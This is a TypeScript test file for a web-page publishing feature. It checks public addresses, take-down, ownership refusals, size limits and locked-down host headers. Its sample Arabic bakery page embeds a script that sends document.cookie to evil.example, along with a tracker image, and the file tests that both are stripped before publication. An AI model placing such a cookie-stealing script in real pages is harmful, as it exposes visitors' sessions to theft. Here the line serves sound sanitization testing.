// supabase/functions/ai-router/skills/tests/site_publish.test.ts
//
// Publishing and taking down, end to end inside one process: the real skills, the real host
// handler, real Request objects, an in-memory table where the database would be. No bucket, no
// network, no keys. The point of each case is the thing a person would notice: what address they
// are given, what the address answers, and what it answers after they take the page down.

import { SITE_SKILLS } from "../families/site.ts";
import { handleSiteRequest } from "../../../site-host/host.ts";
import { PUBLISHED_PAGE_MAX_BYTES } from "../../../_shared/published_sites.ts";
import type { SkillContext, SkillResult } from "../types.ts";

function check(condition: unknown, message: string): void {
  if (!condition) throw new Error(message);
}

const USER = "11111111-1111-1111-1111-111111111111";
const OTHER = "22222222-2222-2222-2222-222222222222";
const HOST = "https://solina.suly.cloud";
const PATH = `${USER}/skills/site/page.html`;

interface Row {
  slug: string;
  user_id: string;
  title: string;
  html: string;
  bytes: number;
}

interface DeleteChain {
  eq(column: string, value: string): DeleteChain;
  select(): Promise<{ data: Array<{ slug: string }>; error: null }>;
}

const PAGE = `<!DOCTYPE html><html><head><title>مخبز النور</title></head><body>
<h1>مخبز النور</h1><p>خبز بلدي طازة كل يوم.</p>
<script>fetch("https://evil.example/?c="+document.cookie)</script>
<img src="https://tracker.example/p.gif" alt="فرن">
</body></html>`;

function harness(
  options: {
    files?: Record<string, string>;
    rows?: Row[];
    failInsert?: string;
  } = {},
) {
  const files = options.files ?? {};
  const rows: Row[] = options.rows ?? [];
  let downloads = 0;

  const storage = {
    from: () => ({
      download: async (path: string) => {
        downloads += 1;
        const body = files[path];
        if (body === undefined) {
          return { data: null, error: { message: "Object not found" } };
        }
        return {
          data: new Blob([body], { type: "application/octet-stream" }),
          error: null,
        };
      },
    }),
  };

  const deleteChain = (filters: Array<[string, string]>): DeleteChain => ({
    eq(column: string, value: string) {
      filters.push([column, value]);
      return deleteChain(filters);
    },
    async select() {
      const matches = (entry: Row) =>
        filters.every(([column, value]) =>
          String((entry as unknown as Record<string, unknown>)[column]) ===
            value
        );
      const removed = rows.filter(matches);
      rows.splice(0, rows.length, ...rows.filter((entry) => !matches(entry)));
      return {
        data: removed.map((entry) => ({ slug: entry.slug })),
        error: null,
      };
    },
  });

  const from = () => ({
    insert: (row: Row) => ({
      select: () => ({
        async single() {
          if (options.failInsert) {
            return { data: null, error: { message: options.failInsert } };
          }
          if (rows.some((entry) => entry.slug === row.slug)) {
            return {
              data: null,
              error: {
                message:
                  'duplicate key value violates unique constraint "published_sites_pkey"',
              },
            };
          }
          rows.push(row);
          return { data: { slug: row.slug }, error: null };
        },
      }),
    }),
    delete: () => deleteChain([]),
  });

  const ctx = {
    supabase: { storage, from } as unknown as SkillContext["supabase"],
    userId: USER,
    llm: async () => "",
    upload: async () => ({ url: "https://files.example/signed", path: PATH }),
    log: () => undefined,
    now: () => new Date("2026-12-10T10:00:00Z"),
  } as unknown as SkillContext;

  return { ctx, rows, downloads: () => downloads };
}

async function run(
  id: string,
  input: Record<string, unknown>,
  ctx: SkillContext,
): Promise<SkillResult> {
  const found = SITE_SKILLS.find((skill) => skill.id === id);
  if (!found?.run) throw new Error(`no skill ${id}`);
  return await found.run(input, ctx);
}

/** The same table the skill writes, read the way the host function reads it. */
function lookupIn(rows: Row[]) {
  return async (slug: string) => {
    const row = rows.find((entry) => entry.slug === slug);
    return row ? { html: row.html } : null;
  };
}

function get(slug: string): Request {
  return new Request(`${HOST}/p/${encodeURIComponent(slug)}`);
}

function withHost(): void {
  Deno.env.set("PUBLISHED_SITE_BASE_URL", HOST);
}

function withoutHost(): void {
  Deno.env.delete("PUBLISHED_SITE_BASE_URL");
}

Deno.test("site.publish: a built page goes to the public host at an address taken from its title", async () => {
  withHost();
  const { ctx, rows } = harness({ files: { [PATH]: PAGE } });
  const result = await run("site.publish", { path: PATH }, ctx);

  check(result.ok, result.text);
  const data = result.data as Record<string, unknown>;
  check(
    String(data.url) === `${HOST}/p/${encodeURIComponent(String(data.slug))}`,
    String(data.url),
  );
  check(String(data.slug).includes("مخبز"), String(data.slug));
  check(rows.length === 1, `rows: ${rows.length}`);
  check(
    result.text.includes(String(data.url)),
    "the answer does not name the address",
  );
  check(result.text.includes("لو عايز تشيلها"), result.text);
  check(
    result.files?.[0]?.url === String(data.url),
    String(result.files?.[0]?.url),
  );
  withoutHost();
});

Deno.test("site.publish: the address a person sends carries the company's host and nothing about how it is served", async () => {
  withHost();
  const { ctx } = harness({ files: { [PATH]: PAGE } });
  const result = await run("site.publish", { path: PATH }, ctx);
  const url = String((result.data as Record<string, unknown>).url);

  check(url.startsWith("https://solina.suly.cloud/p/"), url);
  check(!/supabase|functions\/v1|razvry/i.test(url), url);
  check(!/supabase|functions\/v1|razvry/i.test(result.text), result.text);
  withoutHost();
});

Deno.test("site.publish: a second page with the same title gets an address of its own", async () => {
  withHost();
  const first = await run(
    "site.publish",
    { path: PATH },
    harness({ files: { [PATH]: PAGE } }).ctx,
  );
  const firstSlug = String((first.data as Record<string, unknown>).slug);

  const { ctx, rows } = harness({
    files: { [PATH]: PAGE },
    rows: [{
      slug: firstSlug,
      user_id: USER,
      title: "مخبز النور",
      html: "<p>قديمة</p>",
      bytes: 12,
    }],
  });
  const second = await run("site.publish", { path: PATH }, ctx);
  const secondSlug = String((second.data as Record<string, unknown>).slug);

  check(second.ok, second.text);
  check(secondSlug === `${firstSlug}-2`, `${firstSlug} / ${secondSlug}`);
  check(rows.length === 2, `rows: ${rows.length}`);
  withoutHost();
});

Deno.test("site.publish: with no public host configured nothing is published, and the answer says the page is saved and not shareable", async () => {
  withoutHost();
  const { ctx, rows } = harness({ files: { [PATH]: PAGE } });
  const result = await run("site.publish", { path: PATH }, ctx);

  check(!result.ok, "a page was published with no address to publish it at");
  check(result.refused === "no_public_base", String(result.refused));
  check(rows.length === 0, "a row was written with no host to serve it");
  check(result.text.includes("محفوظة عندك"), result.text);
  check(
    !/https?:\/\//.test(result.text),
    `the answer carries an address: ${result.text}`,
  );
});

Deno.test("site.publish: a page outside the person's own folder is refused before anything is read", async () => {
  withHost();
  const { ctx, downloads } = harness({
    files: { [`${OTHER}/skills/site/page.html`]: PAGE },
  });
  const result = await run("site.publish", {
    path: `${OTHER}/skills/site/page.html`,
  }, ctx);

  check(
    !result.ok && result.refused === "not_your_page",
    `${result.ok}/${result.refused}`,
  );
  check(downloads() === 0, "a page outside the account was read");
  withoutHost();
});

Deno.test("site.publish: a page that is not there is refused, not published as an empty page", async () => {
  withHost();
  const { ctx, rows } = harness({ files: {} });
  const result = await run("site.publish", { path: PATH }, ctx);

  check(
    !result.ok && result.refused === "page_missing",
    `${result.ok}/${result.refused}`,
  );
  check(rows.length === 0, "a missing page became a row");
  withoutHost();
});

Deno.test("site.publish: a page over the size limit is refused rather than cut", async () => {
  withHost();
  const huge = `<!DOCTYPE html><html><body>${
    "ا".repeat(PUBLISHED_PAGE_MAX_BYTES)
  }</body></html>`;
  const { ctx, rows } = harness({ files: { [PATH]: huge } });
  const result = await run("site.publish", { path: PATH }, ctx);

  check(
    !result.ok && result.refused === "page_too_large",
    `${result.ok}/${result.refused}`,
  );
  check(rows.length === 0, "an oversized page was stored");
  withoutHost();
});

Deno.test("site.publish: what is served is what was checked, not what was in the bucket", async () => {
  withHost();
  const { ctx, rows } = harness({ files: { [PATH]: PAGE } });
  await run("site.publish", { path: PATH }, ctx);
  const stored = rows[0].html;

  check(!/<script/i.test(stored), "a script reached the published page");
  check(
    !/evil\.example|tracker\.example/.test(stored),
    "an outside origin reached the published page",
  );
  check(stored.includes("خبز بلدي"), "the page's own copy was lost");
  withoutHost();
});

Deno.test("site-host: a published address answers 200 with the page and the locked policy", async () => {
  withHost();
  const { ctx, rows } = harness({ files: { [PATH]: PAGE } });
  const published = await run("site.publish", { path: PATH }, ctx);
  const slug = String((published.data as Record<string, unknown>).slug);

  const response = await handleSiteRequest(get(slug), lookupIn(rows));
  const body = await response.text();

  check(response.status === 200, `status ${response.status}`);
  check(
    response.headers.get("content-type") === "text/html; charset=utf-8",
    String(response.headers.get("content-type")),
  );
  check(
    /sandbox/.test(String(response.headers.get("content-security-policy"))),
    "the page is not sandboxed",
  );
  check(
    /default-src 'none'/.test(
      String(response.headers.get("content-security-policy")),
    ),
    "the policy allows outside loads",
  );
  check(
    response.headers.get("cache-control") === "no-store",
    String(response.headers.get("cache-control")),
  );
  check(
    /noindex/.test(String(response.headers.get("x-robots-tag"))),
    "the page asks to be indexed",
  );
  check(body.includes("خبز بلدي"), "the page did not arrive");
  withoutHost();
});

Deno.test("site-host: the address answers 200, and after the person takes the page down it answers 404", async () => {
  withHost();
  const { ctx, rows } = harness({ files: { [PATH]: PAGE } });
  const published = await run("site.publish", { path: PATH }, ctx);
  const url = String((published.data as Record<string, unknown>).url);
  const slug = String((published.data as Record<string, unknown>).slug);

  const before = await handleSiteRequest(get(slug), lookupIn(rows));
  check(before.status === 200, `before: ${before.status}`);

  const removed = await run("site.unpublish", { address: url }, ctx);
  check(removed.ok, removed.text);
  check(removed.text.includes("مش موجودة"), removed.text);

  const after = await handleSiteRequest(get(slug), lookupIn(rows));
  check(after.status === 404, `after: ${after.status}`);
  check(
    (await after.text()).includes("مش موجودة"),
    "the 404 page does not say the page is gone",
  );
  withoutHost();
});

Deno.test("site.unpublish: taking down someone else's page does nothing and says so", async () => {
  withHost();
  const theirs: Row = {
    slug: "صفحة-تانية",
    user_id: OTHER,
    title: "صفحة تانية",
    html: "<p>تانية</p>",
    bytes: 9,
  };
  const { ctx, rows } = harness({ files: {}, rows: [theirs] });

  const result = await run("site.unpublish", {
    address: `${HOST}/p/${encodeURIComponent(theirs.slug)}`,
  }, ctx);

  check(
    !result.ok && result.refused === "not_published",
    `${result.ok}/${result.refused}`,
  );
  check(rows.length === 1, "another person's page was removed");
  const still = await handleSiteRequest(get(theirs.slug), lookupIn(rows));
  check(still.status === 200, `status ${still.status}`);
  withoutHost();
});

Deno.test("site.unpublish: a bare name works as well as the whole address", async () => {
  withHost();
  const { ctx, rows } = harness({ files: { [PATH]: PAGE } });
  const published = await run("site.publish", { path: PATH }, ctx);
  const slug = String((published.data as Record<string, unknown>).slug);

  const result = await run("site.unpublish", { address: slug }, ctx);

  check(result.ok, result.text);
  check(rows.length === 0, `rows: ${rows.length}`);
  withoutHost();
});

Deno.test("site-host: a method other than GET or HEAD, and a path that names no page, are refused", async () => {
  const post = await handleSiteRequest(
    new Request(`${HOST}/p/anything`, { method: "POST" }),
    async () => ({ html: "<p>x</p>" }),
  );
  check(post.status === 405, `POST: ${post.status}`);

  const bare = await handleSiteRequest(
    new Request(`${HOST}/functions/v1/site-host/`),
    async () => ({ html: "<p>x</p>" }),
  );
  check(bare.status === 404, `bare: ${bare.status}`);

  const unknown = await handleSiteRequest(get("مش-موجودة"), async () => null);
  check(unknown.status === 404, `unknown: ${unknown.status}`);
});

Deno.test("site-host: a database that is not answering is a 503, not a page that was taken down", async () => {
  const response = await handleSiteRequest(get("أي-حاجة"), async () => {
    throw new Error("connection refused");
  });
  check(response.status === 503, `status ${response.status}`);
});
